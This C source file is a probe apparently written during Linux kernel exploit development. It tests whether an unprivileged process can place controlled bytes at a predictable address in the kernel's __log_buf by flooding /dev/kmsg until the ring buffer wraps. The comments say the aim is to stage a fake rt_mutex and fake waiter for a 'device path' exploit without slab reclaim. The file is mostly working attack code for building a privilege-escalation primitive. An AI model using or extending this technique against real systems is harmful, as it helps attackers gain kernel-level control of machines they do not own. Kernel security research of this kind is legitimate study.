/* kmsg_probe -- can an unprivileged process place controlled bytes at a KNOWN
 * .bss address, without any slab reclaim?
 *
 * /dev/kmsg writes go through printk_emit() into __log_buf, a 1 MiB static
 * buffer in .bss whose address kallsyms gives us.  It is a ring buffer:
 * log_store() appends at log_next_idx and, when the next record would not fit,
 * resets log_next_idx to 0 and wraps.  If that is true, then after forcing one
 * wrap the very next message starts at a *deterministic* offset, which is the
 * primitive the device path needs -- the fake rt_mutex and fake waiter could be
 * written there by an ordinary write() instead of by reclaiming a slab.
 *
 * This probe writes enough filler to force a wrap, then one tagged record, so
 * the host can look for the tag inside __log_buf and report its offset.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#define TAG "KMSGTAG0123456789abcdefghijklmnopqrstuvwxyz"

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[km] start pid=%d uid=%d\n", (int)getpid(), (int)getuid());

	int fd = open("/dev/kmsg", O_WRONLY | O_CLOEXEC);
	printf("[km] /dev/kmsg fd=%d errno=%d\n", fd, errno);
	if (fd < 0)
		return 1;

	/* Fill the 1 MiB ring completely so the next record has to wrap.  Each
	 * write may be capped, so count what actually got in. */
	char filler[1000];
	memset(filler, 'A', sizeof(filler));
	filler[0] = '<';
	filler[1] = '6';
	filler[2] = '>';
	long total = 0;
	for (int i = 0; i < 2200; i++) {
		char rec[1008];
		memcpy(rec, filler, sizeof(filler));
		memcpy(rec + 8, "FILLER", 6);
		ssize_t n = write(fd, rec, sizeof(rec));
		if (n <= 0)
			break;
		total += n;
	}
	printf("[km] filler written=%ld errno=%d\n", total, errno);

	/* Now one tagged record.  If the ring wrapped, this lands at a small,
	 * deterministic offset in __log_buf. */
	char tagged[256];
	memset(tagged, 0, sizeof(tagged));
	int n = snprintf(tagged, sizeof(tagged), "<6>%s", TAG);
	for (int i = n; i < 96; i++)
		tagged[i] = (char)('a' + (i % 26));
	ssize_t w = write(fd, tagged, 96);
	printf("[km] tagged write=%zd errno=%d\n", w, errno);

	/* A second tagged record immediately after, so the host can also measure
	 * the record-to-record delta (that is what tells us whether the layout is
	 * predictable rather than accidental). */
	for (int i = 0; i < 96; i++)
		tagged[i] = (char)('A' + (i % 26));
	memcpy(tagged, "<6>", 3);
	memcpy(tagged + 3, "KMSGTAG2", 8);
	w = write(fd, tagged, 96);
	printf("[km] tagged2 write=%zd errno=%d\n", w, errno);

	close(fd);
	printf("[km] done\n");
	return 0;
}
